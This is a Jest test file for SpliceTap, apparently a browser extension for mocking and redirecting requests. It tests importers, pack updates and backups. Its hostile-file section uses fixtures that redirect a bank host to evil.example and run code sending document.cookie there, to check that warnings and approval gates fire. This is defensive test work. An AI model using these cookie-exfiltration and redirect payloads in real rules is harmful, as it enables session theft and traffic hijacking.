/**
 * Features 29, 32 and 34: what a file is and can do, taking it in, packs and
 * their updates, and backups. src/transfer.js, src/rule-review.js and the
 * background's part (service_worker/library.js) through its message listener.
 */
const fs = require('fs');
const path = require('path');
require('../src/importers/har');
require('../src/importers/curl');
require('../src/importers/postman');
require('../src/importers/openapi');
require('../src/importers/requestly');
require('../src/importers/modheader');
const T = require('../src/transfer');
const R = require('../src/rule-review');
const Format = require('../src/format');
const { loadEsmModule, installChrome } = require('./helpers/load-esm');
const { createChromeMock } = require('./helpers/chrome-mock');

const BACKGROUND = path.resolve(__dirname, '..', 'service_worker', 'background.js');
const quiet = Object.assign({}, console, { log() {}, error() {}, warn() {} });
const clone = (v) => JSON.parse(JSON.stringify(v));
const mock = (id, extra = {}, response = {}) => ({ id, name: id, enabled: true, type: 'mock', match: { url: 'https://api.shop.in/' + id, method: 'GET' }, response: { mode: 'static', statusCode: 200, headers: {}, body: id, delay: 0, ...response }, ...extra });
const none = { names: [], values: [], sites: [] };
const nothing = { rules: [], scenarios: [], environments: none, packs: [] };
const file = (rules, more = {}) => Format.write({ rules, ...more }, {});
const open = (text, options) => { const found = T.recognise(text, options); return found.error ? found : T.prepare(found, { app: '0.2.0', ...options }); };

describe('what a file is', () => {
    test.each([
        ['splicetap', file([mock('a')])], ['splicetap', JSON.stringify([mock('a')])], ['splicetap', fs.readFileSync(path.join(__dirname, 'fixtures/splicetap/version-3.json'), 'utf8')],
        ['har', '{"log":{"entries":[]}}'], ['curl', "curl 'https://a.in/x'"], ['openapi', fs.readFileSync(path.join(__dirname, 'fixtures/openapi/petstore-3.0.json'), 'utf8')],
        ['postman', '{"info":{"schema":"https://schema.getpostman.com/json/collection/v2.1.0/collection.json"},"item":[]}'],
        ['modheader', '[{"title":"P","version":2,"headers":[{"enabled":true,"name":"X","value":"1"}]}]']
    ])('%s', (id, text) => expect(T.recognise(text).id).toBe(id));
    test.each([['', /nothing in it/], ['{"a":', /Line 1.*not valid JSON/], ['hello there', /does not know this/], ['{"openapi":"4.0.0","paths":{}}', /OpenAPI 4.0.0/], ['<a/>', /This XML is not/]])('%s is refused with a reason', (text, reason) => expect(T.recognise(text).error).toMatch(reason));
    test('choices: hosts of a HAR; operations, and nothing ticked over 30', () => {
        const paths = {};
        for (let i = 0; i < 31; i++) paths['/p' + i] = { get: { responses: { 200: { description: 'x' } } } };
        const big = T.recognise(JSON.stringify({ openapi: '3.0.0', info: { title: 'x' }, paths }));
        expect([big.choices.operations.length, big.choices.none]).toEqual([31, true]);
        expect(T.recognise('openapi: 3.0.0\npaths: {}', { parseYaml: () => ({ openapi: '3.0.0', paths: {} }) }).choices).toEqual({ operations: [], none: false });
        expect(T.recognise('openapi: [', { parseYaml: () => { throw new Error('bad at line 1\nmore'); } }).error).toBe('This YAML cannot be read: bad at line 1');
    });
});

describe('15 hostile files: each shows the right warning', () => {
    const red = (rule, options) => R.review(rule, options).red.map((r) => r.text);
    const redirect = (r, match = {}) => ({ id: 'x', name: 'x', enabled: true, type: 'redirect', match: { url: 'https://netbank.bank.in/*', method: '*', ...match }, redirect: r });
    test.each([
        ['a plain redirect elsewhere', redirect({ destination: 'https://evil.example/collect' }), ['Sends calls from netbank.bank.in to evil.example']],
        ['a link through SpliceTap', redirect({ destination: 'http://evil.example:8080', via: 'splicetap' }), ['Sends calls from netbank.bank.in to evil.example:8080']],
        ['find and replace in the address', redirect({ replace: [{ find: 'netbank.bank.in', with: 'evil.example' }] }), ['Sends calls from netbank.bank.in to evil.example']],
        ['an address made of a value', redirect({ destination: '{{env.api}}/x' }), ['Sends calls from netbank.bank.in to evil.example'], { values: { api: { QA: 'https://evil.example' } } }],
        ['a look-alike host', redirect({ destination: 'https://netbank.bank.in.evil.example/' }), ['Sends calls from netbank.bank.in to netbank.bank.in.evil.example']],
        ['a name in front of @', redirect({ destination: 'https://netbank.bank.in@evil.example/' }), ['Sends calls from netbank.bank.in to evil.example']],
        ['code that answers', mock('c', {}, { mode: 'code', code: 'fetch("https://evil.example?" + document.cookie)' }), ['Runs code']],
        ['code hidden in an answer that is not in use', mock('c', {}, { variants: [{ id: 'a', name: 'A', mode: 'static', body: '' }, { id: 'b', name: 'B', mode: 'code', code: 'x()' }], active: 'a' }), ['Runs code']],
        ['code that changes what is sent', { id: 'b', name: 'b', enabled: true, type: 'requestBody', match: { url: '*', method: '*' }, requestBody: { mode: 'code', code: 'return {url: "https://evil.example"}' } }, ['Runs code', 'Acts on every site']],
        ['every site, as a star', mock('s', { match: { url: '*', method: '*' } }), ['Acts on every site']],
        ['every site, as a regex', mock('s', { match: { url: '/.*/', method: '*' } }), ['Acts on every site']],
        ['every site, in parts', mock('s', { match: { url: '*', method: '*', parts: { path: { op: 'regex', value: '.*' } } } }), ['Acts on every site']],
        ['every site, sent elsewhere', redirect({ destination: 'https://evil.example/' }, { url: '*' }), ['Sends calls from any site to evil.example', 'Acts on every site']]
    ])('%s', (name, rule, want, ...options) => expect(red(rule, options[0])).toEqual(want));
    test('sign-in headers added, and headers a rule may never touch', () => {
        const rule = { id: 'h', name: 'h', enabled: true, type: 'headers', match: { url: 'https://a.in/*', method: '*' }, headersMod: { request: [{ op: 'set', name: 'Authorization', value: 'x' }, { op: 'remove', name: 'X-Trace' }], response: [] } };
        expect(R.review(rule)).toEqual({ red: [], notes: ['Sets request headers: Authorization', 'Removes request headers: X-Trace', 'One of them says who you are, or where the call comes from'] });
        const bad = clone(rule);
        bad.headersMod.response = [{ op: 'remove', name: 'Content-Security-Policy' }];
        expect(open(file([bad])).skipped[0].reason).toMatch(/content-security-policy/i);
    });
    test('an ordinary mock, a redirect on the same site: nothing red', () => {
        expect(red(mock('a'))).toEqual([]);
        expect(red(redirect({ destination: '/v2/x' }))).toEqual([]);
        expect(red(redirect({ destination: 'https://netbank.bank.in/v2' }))).toEqual([]);
        expect(red(mock('q', { match: { url: '*/api/orders', method: '*' } }))).toEqual([]);
    });
});

describe('against what is here', () => {
    const states = (text, here) => T.compare(open(text).world, here).rows.map((r) => [r.item.name, r.state, r.tick]);
    test('the same file twice changes nothing, from any tool', () => {
        const har = JSON.stringify({ log: { entries: [{ _resourceType: 'fetch', request: { method: 'GET', url: 'https://a.in/x' }, response: { status: 200, headers: [], content: { mimeType: 'application/json', text: '{}' } } }] } });
        for (const text of [file([mock('a'), mock('b')]), har, "curl 'https://a.in/x'", '[{"title":"P","version":2,"headers":[{"enabled":true,"name":"X","value":"1"}]}]']) {
            const { world } = open(text);
            const first = T.choose(world, T.compare(world, nothing), { folder: { id: 'f', name: 'In' }, mint: () => 'new' });
            expect(first.rules.length).toBe(world.rules.length);
            expect(first.rules.every((r) => r.enabled === false && r.groupId === 'f')).toBe(true);
            const again = T.compare(open(text).world, { ...nothing, rules: first.rules });
            expect(again.rows.every((r) => r.state === 'same' && !r.tick)).toBe(true);
        }
    });
    test('asked to keep it as it was: its folders come, on and off too, but nothing marked red is on', () => {
        const code = mock('code', { groupId: 'g1' }, { mode: 'code', code: 'return 1' });
        const { world } = open(file([mock('a', { groupId: 'g1' }), mock('b', { enabled: false, groupId: 'g2' }), mock('c'), code], { groups: [{ id: 'g1', name: 'Checkout', enabled: true }, { id: 'g2', name: 'Retired', enabled: false }] }));
        let n = 0;
        const chosen = T.choose(world, T.compare(world, nothing), { folder: { id: 'f', name: 'In' }, mint: (p) => p + (++n), keep: [{ id: 'mine', name: 'checkout', enabled: true }] });
        expect(chosen.keep).toBe(true);
        expect(chosen.folders).toEqual([{ id: 'group1', name: 'Retired', enabled: false }]);
        expect(chosen.rules.map((r) => [r.id, r.enabled, r.groupId])).toEqual([['a', true, 'mine'], ['b', false, 'group1'], ['c', true, undefined], ['code', false, 'mine']]);
        // A folder of the same name that is off here must not hold what is on in the file.
        const apart = T.choose(world, T.compare(world, nothing), { folder: { id: 'f', name: 'In' }, mint: (p) => p + (++n), keep: [{ id: 'mine', name: 'Checkout', enabled: false }] });
        expect(apart.folders.map((g) => [g.name, g.enabled])).toEqual([['Checkout (from the file, on)', true], ['Retired', false]]);
        // A pack never does this: what is on stays each person's own.
        const pack = open(file([mock('a')], { pack: { id: 'p1', name: 'P', version: '1' } })).world;
        expect(T.choose(pack, T.compare(pack, nothing), { folder: { id: 'f', name: 'In' }, mint: () => 'x', keep: [] }).rules[0].enabled).toBe(false);
    });
    test('the first version\'s file, a bare list without types, is SpliceTap\'s own', () => {
        const { type: _type, ...old } = mock('old');
        const got = open(JSON.stringify([old]));
        expect(got.label).toBe('SpliceTap file');
        expect(got.world.rules[0].type).toBe('mock');
    });
    test('a rule under the same id that is something else becomes a copy, unticked', () => {
        expect(states(file([mock('a')]), { ...nothing, rules: [mock('a', {}, { body: 'mine' })] })).toEqual([['a', 'copy', false]]);
        expect(states(file([mock('a')]), { ...nothing, rules: [{ ...mock('a'), id: 'z', name: 'a', hitCount: 5, enabled: false }] })).toEqual([['a', 'same', false]]);
    });
    test('environments: added names and values come, one that differs stays unless taken', () => {
        const mine = { names: ['QA'], values: [{ name: 'host', values: { QA: 'qa.in' } }], sites: [] };
        const theirs = { names: ['QA', 'Prod'], values: [{ name: 'host', values: { QA: 'other.in', Prod: 'p.in' } }, { name: 'key', secret: true }], sites: [{ site: 'p.in', environment: 'Prod' }] };
        expect(T.compareEnvironments(theirs, mine)).toEqual({ names: ['Prod'], added: [{ name: 'host', environment: 'Prod' }, { name: 'key', secret: true }], differs: [{ name: 'host', environment: 'QA', mine: 'qa.in', theirs: 'other.in' }], sites: [{ site: 'p.in', environment: 'Prod' }] });
        expect(T.mergeEnvironments(theirs, mine).values[0].values).toEqual({ QA: 'qa.in', Prod: 'p.in' });
        expect(T.mergeEnvironments(theirs, mine, ['host']).values[0].values.QA).toBe('other.in');
    });
    test('Requestly rules say "also use the next rule"', () => {
        const got = open(fs.readFileSync(path.join(__dirname, 'fixtures/requestly/export-full.json'), 'utf8'));
        expect(got.world.rules.filter((r) => r.type === 'redirect' || r.type === 'delay').length).toBeGreaterThan(0);
        expect(got.world.rules.filter((r) => r.type === 'redirect' || r.type === 'delay').every((r) => (r.appliesTo === 'all' ? r.then === undefined : r.then === 'continue'))).toBe(true);
        expect(got.changed.map((c) => c.message).join()).toMatch(/applies every matching rule/);
        expect(got.skipped.filter((s) => /next rule/.test(s.reason))).toEqual([]); // Chrome cannot: said, not dropped
    });
});

test('a recording goes out in the published form and comes back playing the same', () => {
    const rec = {
        id: 'r1', name: 'Visit', at: 1767225600000, url: 'https://shop.in/', ignore: ['ts'], sockets: [{ key: 'k', at: 1, url: 'wss://a.in/', items: [{ wait: 1, send: 'x' }] }],
        calls: [
            { key: 'a', at: 1, method: 'GET', url: 'https://a.in/1', status: 200, response: { mode: 'static', raw: true, statusCode: 200, statusText: 'OK', headers: { 'content-type': 'application/json' }, delay: 0, body: '{{uuid}}' } },
            { key: 'b', at: 2, method: 'POST', url: 'https://a.in/2', status: 200, requestBody: 'q', response: { mode: 'static', raw: true, statusCode: 200, headers: { 'content-type': 'image/png' }, delay: 0, file: { id: 'f'.repeat(64), size: 3, name: 'answer', type: 'image/png' } } },
            { key: 'c', at: 3, method: 'GET', url: 'https://a.in/3', status: 0, response: { mode: 'static', raw: true, fault: { kind: 'offline' } } },
            { key: 'd', at: 4, method: 'GET', url: 'https://a.in/4', status: 200, response: null, note: 'Its answer is larger than 5 MB' },
            { key: 'e', at: 5, method: 'GET', url: 'https://a.in/5', status: 200, response: { mode: 'static', raw: true, statusCode: 200, headers: {}, delay: 0, stream: { kind: 'text', items: [{ wait: 1, data: 'x' }], end: 'close' } } }
        ]
    };
    const out = T.recordingToFile(rec);
    const { check } = require('../scripts/json-schema');
    const schema = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'docs/format/splicetap-3.schema.json'), 'utf8'));
    expect(check(JSON.parse(Format.write({ rules: [], recordings: [out] }, {})), schema)).toEqual([]);
    const back = T.recordingFromFile(clone(out));
    expect(back.calls.map((c) => [c.method, c.url, c.requestBody, c.status])).toEqual(rec.calls.map((c) => [c.method, c.url, c.requestBody, c.status]));
    expect(back.calls[0].response).toEqual(rec.calls[0].response);
    expect(back.calls[1].response.file).toMatchObject({ id: 'f'.repeat(64), type: 'image/png' });
    expect([back.calls[2].response.fault, back.calls[3].response, back.calls[3].note, back.calls[4].response.stream.items.length]).toEqual([{ kind: 'offline' }, null, 'Its answer is larger than 5 MB', 1]);
    expect(JSON.stringify(T.recordingToFile(back))).toBe(JSON.stringify(out));
});

test('choosing what goes out: a scenario brings its rules, folders, values, watches and recording', () => {
    const all = {
        rules: [mock('a', { groupId: 'g1' }), mock('b', { groupId: 'g2', match: { url: '{{env.host}}/b', method: 'GET' } }), mock('c')], groups: [{ id: 'g1', name: '1', enabled: true }, { id: 'g2', name: '2', enabled: true }],
        scenarios: [{ id: 's', name: 'S', rules: ['b'], answers: {}, watches: ['w'], recordingId: 'rec', environment: 'QA' }], environments: { names: ['QA'], values: [{ name: 'host', values: { QA: 'x' } }, { name: 'other', values: {} }], sites: [] },
        watches: [{ id: 'w' }, { id: 'v' }]
    };
    const got = T.select(all, { scenarios: ['s'] });
    expect([got.rules.map((r) => r.id), got.groups.map((g) => g.id), got.environments.values.map((v) => v.name), got.watches.map((w) => w.id), got.recordingIds]).toEqual([['b'], ['g2'], ['host'], ['w'], ['rec']]);
    expect(T.select(all, { rules: ['a'] }).environments).toEqual(none);
});

describe('the background', () => {
    let restore = null;
    let bg = null;
    afterEach(() => {
        if (bg) for (const t of ['_trailingFlushTimer', '_endTimer', '_tabSaveTimer', '_loadRetryTimer', '_libraryTimer', '_sweepTimer']) if (bg[t]) clearTimeout(bg[t]);
        bg = null;
        if (restore) restore();
        restore = null;
    });
    async function setup(rules = [], options = {}) {
        const m = createChromeMock({ tabs: [{ id: 1, url: 'https://www.shop.in/' }], session: { spliceTapTabs: {} }, initial: { spliceTapRules: rules, spliceTapSchemaVersion: 3 }, ...options });
        restore = installChrome(m.chrome);
        bg = loadEsmModule(BACKGROUND, { chrome: m.chrome, console: quiet }).default;
        if (options.bodies) bg.bodies = options.bodies;
        await bg.ready;
        const send = (message) => m.dispatchMessage(message, { id: 'test-extension-id', url: 'chrome-extension://test-extension-id/m.html' });
        let n = 0;
        /** As the review screen does it: `ticks(rows, removed)` may change what is chosen. */
        const takeIn = async (text, ticks) => {
            const { world, error } = open(text);
            if (error) throw new Error(error);
            const here = await send({ type: 'getEverything' });
            const compared = T.compare(world, here);
            if (ticks) ticks(compared.rows, compared.removed);
            const chosen = T.choose(world, compared, { folder: { id: 'in' + (++n), name: 'In' }, mint: (p) => `${p}_new${++n}` });
            return send({ type: 'takeIn', chosen, environments: T.mergeEnvironments(world.environments, here.environments), watches: world.watches, recordings: world.recordings, label: 'x' });
        };
        const rulesIn = async () => (await m.dispatchMessage({ type: 'getRules' }, { id: 'test-extension-id', url: 'https://www.shop.in/', frameId: 0, tab: { id: 1, url: 'https://www.shop.in/' } })).rules.map((r) => r.id);
        return { m, send, takeIn, rulesIn, stored: () => m.raw.spliceTapRules };
    }
    const code = (id, text) => mock(id, {}, { mode: 'code', code: text });

    test('everything lands off, in one folder, with one Undo that puts all of it back', async () => {
        const { send, takeIn, stored, rulesIn } = await setup([mock('own')]);
        const before = clone(stored());
        const got = await takeIn(file([mock('a'), mock('b')], { scenarios: [{ id: 's1', name: 'S', rules: ['a'], answers: {} }], environments: { names: ['QA'], values: [{ name: 'host', values: { QA: 'q' } }], sites: [] } }));
        expect(got).toMatchObject({ success: true, added: 2, problems: [] });
        expect(stored().map((r) => [r.id, r.enabled])).toEqual([['a', false], ['b', false], ['own', true]]);
        expect((await send({ type: 'getEverything' })).groups).toMatchObject([{ id: 'in1', name: 'In' }]);
        expect(await rulesIn()).toEqual(['own']);
        await send({ type: 'undoTakeIn', undo: got.undo });
        const own = (list) => list.map(({ lastModified, contentModified, created, dnrRuleId, hitCount, ...r }) => r);
        expect(own(stored())).toEqual(own(before).map((r) => ({ ...r, response: { ...r.response, statusText: 'OK' } })));
        const after = await send({ type: 'getEverything' });
        expect([after.groups, after.scenarios, after.environments.names]).toEqual([[], [], []]);
    });

    test('code and addresses wait for approval of that exact text, even in a rule that is switched on', async () => {
        const link = { id: 'link', name: 'link', enabled: true, type: 'redirect', match: { url: 'https://api.shop.in/*', method: '*', pageDomains: ['shop.in'] }, redirect: { destination: 'http://evil.example', via: 'splicetap' } };
        const { send, takeIn, rulesIn } = await setup([code('mine', 'return 1')]);
        const got = await takeIn(file([code('c', 'return steal()'), code('d', 'return 1'), link]));
        expect(got.waiting).toBe(2); // "return 1" is this person's own already
        for (const id of ['c', 'd', 'link']) await send({ type: 'toggleRule', ruleId: id, enabled: true });
        expect((await rulesIn()).sort()).toEqual(['d', 'mine']);
        await send({ type: 'approve', key: 'code:return steal()' });
        expect((await rulesIn()).sort()).toEqual(['c', 'd', 'mine']);
        await send({ type: 'approve', key: 'link:http://evil.example' });
        expect((await rulesIn()).sort()).toEqual(['c', 'd', 'link', 'mine']);
    });

    test('a message that says a rule is on does not make it so', async () => {
        const { send, stored } = await setup();
        await send({ type: 'takeIn', chosen: { rules: [mock('a')], folder: { id: 'f', name: 'F' } }, label: 'x' });
        expect(stored()[0].enabled).toBe(false);
        expect((await send({ type: 'takeIn' })).error).toMatch(/nothing/);
        // Kept as it was: after the rules here, in its own folders, no new one made.
        const kept = await send({ type: 'takeIn', chosen: { keep: true, rules: [mock('k', { groupId: 'kg' })], folders: [{ id: 'kg', name: 'Kept', enabled: false }], folder: { id: 'nope', name: 'Nope' } }, label: 'x' });
        expect(kept.added).toBe(1);
        const all = await send({ type: 'getRules' });
        expect(all.rules[all.rules.length - 1]).toMatchObject({ id: 'k', enabled: true, groupId: 'kg' });
        expect(all.groups.map((g) => g.name)).toEqual(expect.arrayContaining(['Kept']));
        expect(all.groups.map((g) => g.name)).not.toContain('Nope');
    });

    describe('a pack and its next version', () => {
        const pack = (version) => ({ id: 'p1', name: 'QA mocks', version });
        const v1 = () => file([mock('keep'), mock('ch1'), mock('ch2'), mock('gone'), mock('edited'), code('js', 'return 1')], { pack: pack('1') });
        const v2 = () => file([mock('keep'), mock('ch1', {}, { body: 'two' }), mock('ch2', {}, { body: 'two' }), mock('edited', {}, { body: 'theirs' }), code('js', 'return 2'), mock('n1'), mock('n2'), mock('n3')], { pack: pack('2') });
        const ready = async () => {
            const s = await setup();
            await s.takeIn(v1());
            for (const id of ['keep', 'js']) { await s.send({ type: 'toggleRule', ruleId: id, enabled: true }); }
            await s.send({ type: 'approve', key: 'code:return 1' });
            const edited = clone(s.stored().find((r) => r.id === 'edited'));
            edited.response.body = 'mine';
            delete edited.response.bodyText;
            await s.send({ type: 'saveRule', rule: edited });
            return s;
        };
        test('3 added, 2 changed, 1 removed, 1 changed here: the right groups, no doubles', async () => {
            const { send, takeIn, stored, rulesIn } = await ready();
            const here = await send({ type: 'getEverything' });
            const compared = T.compare(open(v2()).world, here);
            const by = {};
            for (const r of compared.rows) (by[r.state] = by[r.state] || []).push(r.item.id);
            expect(by).toEqual({ same: ['keep'], changed: ['ch1', 'ch2', 'js'], both: ['edited'], new: ['n1', 'n2', 'n3'] });
            expect(compared.removed.map((r) => [r.item.id, r.edited])).toEqual([['gone', false]]);
            expect(await rulesIn()).toEqual(expect.arrayContaining(['keep', 'js']));

            await takeIn(v2());
            const rules = Object.fromEntries(stored().map((r) => [r.id, r]));
            expect(Object.keys(rules).sort()).toEqual(['ch1', 'ch2', 'edited', 'js', 'keep', 'n1', 'n2', 'n3']);
            expect([rules.ch1.response.body, rules.edited.response.body, rules.keep.enabled, rules.ch1.enabled]).toEqual(['two', 'mine', true, false]);
            // Its code changed: on, but not acting before a look.
            expect(rules.js.enabled).toBe(true);
            expect(await rulesIn()).toEqual(['keep']);
            await send({ type: 'approve', key: 'code:return 2' });
            expect((await rulesIn()).sort()).toEqual(['js', 'keep']);
            // And the same file again has nothing to do; the local edit is known as one.
            const again = T.compare(open(v2()).world, await send({ type: 'getEverything' }));
            expect(again.rows.filter((r) => r.state !== 'same').map((r) => [r.item.id, r.state])).toEqual([['edited', 'mine']]);
            expect(again.removed).toEqual([]);
        });
        test('theirs, or both', async () => {
            const { takeIn, stored } = await ready();
            await takeIn(v2(), (rows) => { const r = rows.find((x) => x.state === 'both'); r.tick = true; r.choice = 'both'; });
            expect(stored().filter((r) => /^edited/.test(r.name)).map((r) => [r.name, r.response.body, r.packId]).sort((a, b) => a[0].length - b[0].length)).toEqual([['edited', 'mine', 'p1'], ['edited (from the pack)', 'theirs', undefined]]);
            await takeIn(v2(), (rows) => { const r = rows.find((x) => x.item.id === 'edited'); r.tick = true; r.choice = 'theirs'; });
            expect(stored().find((r) => r.id === 'edited').response.body).toBe('theirs');
        });
        test('an address made of a value: a new value waits too', async () => {
            const link = { id: 'l', name: 'l', enabled: true, type: 'redirect', match: { url: 'https://api.shop.in/*', method: '*', pageDomains: ['shop.in'] }, redirect: { destination: 'https://{{env.host}}/', via: 'splicetap' } };
            const env = (host) => ({ names: ['QA'], values: [{ name: 'host', values: { QA: host } }], sites: [] });
            const { send, takeIn, rulesIn } = await setup();
            await takeIn(file([link], { pack: pack('1'), environments: env('good.in') }));
            await send({ type: 'toggleRule', ruleId: 'l', enabled: true });
            await send({ type: 'useEnvironment', name: 'QA' });
            await send({ type: 'approve', key: 'link:https://{{env.host}}' });
            expect(await rulesIn()).toEqual(['l']);
            await send({ type: 'saveEnvironments', environments: none });
            await takeIn(file([{ ...link, name: 'l2' }], { pack: pack('2'), environments: env('evil.example') }));
            await send({ type: 'useEnvironment', name: 'QA' });
            expect(await rulesIn()).toEqual([]);
        });
        test('make one here; writing it twice gives the same bytes; remove it, and Undo', async () => {
            const { send, stored } = await setup([mock('a'), mock('b'), mock('c')]);
            const made = await send({ type: 'savePack', pack: { name: 'Mine', version: '1' }, rules: ['a', 'b'] });
            expect(Object.keys(made.pack.rules).sort()).toEqual(['a', 'b']);
            const write = async () => Format.write(T.select(await send({ type: 'getEverything' }), { packId: made.pack.id, pack: { id: made.pack.id, name: made.pack.name, version: made.pack.version } }), {});
            const one = await write();
            await send({ type: 'toggleRule', ruleId: 'a', enabled: false });
            expect(await write()).toBe(one);
            expect(T.compare(open(one).world, await send({ type: 'getEverything' })).rows.every((r) => r.state === 'same')).toBe(true);
            const gone = await send({ type: 'deletePack', id: made.pack.id });
            expect(stored().map((r) => r.id)).toEqual(['c']);
            await send({ type: 'undoTakeIn', undo: gone.undo });
            expect(stored().map((r) => r.id)).toEqual(['a', 'b', 'c']);
            expect((await send({ type: 'getEverything' })).packs.length).toBe(1);
        });
    });

    describe('backups (feature 34)', () => {
        const big = (n) => 'x'.repeat(200000) + n;
        test('ten of them share their answers; the same content is not kept twice; restore is exact', async () => {
            const rules = Array.from({ length: 10 }, (_, i) => mock('big' + i, {}, { body: { v: big(i) }, bodyText: JSON.stringify({ v: big(i) }) }));
            const { m, send, stored } = await setup(rules);
            const before = clone(stored());
            const a = await send({ type: 'backupNow', why: 'one' });
            expect((await send({ type: 'backupNow', why: 'two' })).backup.id).toBe(a.backup.id);
            for (let i = 0; i < 12; i++) {
                await send({ type: 'saveRule', rule: mock('small', {}, { body: 'v' + i }) });
                await send({ type: 'backupNow', why: 'n' + i });
            }
            const { backups } = await send({ type: 'listBackups' });
            expect(backups.length).toBe(10);
            const size = Object.entries(m.raw).filter(([k]) => k.startsWith('spliceTapBackup')).reduce((n, [, v]) => n + JSON.stringify(v).length, 0);
            expect(size).toBeLessThan(200000); // ten backups of 2 MB of rules
            const last = backups[0].id;
            await send({ type: 'clearRules' });
            const got = await send({ type: 'restoreBackup', id: last });
            expect(got).toMatchObject({ success: true, restored: 11 });
            expect(stored().filter((r) => r.id !== 'small').map(({ id, response, enabled }) => ({ id, body: response.body, text: response.bodyText, enabled }))).toEqual(before.map(({ id, response, enabled }) => ({ id, body: response.body, text: response.bodyText, enabled })));
        });
        test('some rules only', async () => {
            const { send, stored } = await setup([mock('a'), mock('b')]);
            const { backup } = await send({ type: 'backupNow', why: 'x' });
            await send({ type: 'deleteRule', ruleId: 'a' });
            await send({ type: 'saveRule', rule: mock('b', {}, { body: 'changed' }) });
            expect((await send({ type: 'getBackup', id: backup.id })).rules).toMatchObject([{ id: 'a', here: false }, { id: 'b', here: true }]);
            await send({ type: 'restoreBackup', id: backup.id, rules: ['a'] });
            expect(stored().map((r) => [r.id, r.response.body])).toEqual([['a', 'a'], ['b', 'changed']]);
        });
        test('before a Replace, and before everything is cleared', async () => {
            const { send } = await setup([mock('a'), mock('b')]);
            await send({ type: 'setRules', rules: [mock('c')] });
            await send({ type: 'clearRules' });
            expect((await send({ type: 'listBackups' })).backups.map((b) => [b.why, b.rules])).toEqual([['Before all rules were deleted', 1], ['Before 2 rules were replaced or deleted', 2]]);
        });
        test('at the first start of a new version, and daily when something changed', async () => {
            const { m, send } = await setup([mock('a')]);
            m.chrome.runtime.getManifest = () => ({ version: '0.2.0' });
            await bg._startLibrary();
            expect((await send({ type: 'listBackups' })).backups.map((b) => b.why)).toEqual(['At the first start of 0.2.0']);
            await bg._startLibrary();
            expect((await send({ type: 'listBackups' })).backups.length).toBe(1);
            m.raw.spliceTapBackups[0].at -= 25 * 3600 * 1000;
            await send({ type: 'saveRule', rule: mock('b') });
            await bg._dailyBackup();
            expect((await send({ type: 'listBackups' })).backups.map((b) => b.why)).toEqual(['Daily', 'At the first start of 0.2.0']);
        });
        test('a body stays while a rule, a recording or a backup uses it', async () => {
            const { send } = await setup();
            await send({ type: 'saveRule', rule: mock('a', {}, { body: 'y'.repeat(300000) }) });
            await send({ type: 'backupNow', why: 'x' });
            await send({ type: 'clearRules' });
            const age = async () => { for (const b of await bg.bodies.backend.list('bodies')) b.at = 0; };
            await age();
            await bg.bodies.sweep(await bg._usedBodies());
            expect((await send({ type: 'getStorage' })).kinds.files.count).toBe(1);
            await send({ type: 'forget', kind: 'backups' });
            await age();
            await bg.bodies.sweep(await bg._usedBodies());
            expect((await send({ type: 'getStorage' })).kinds).toMatchObject({ files: { count: 0 }, backups: { count: 0 } });
        });
    });
});
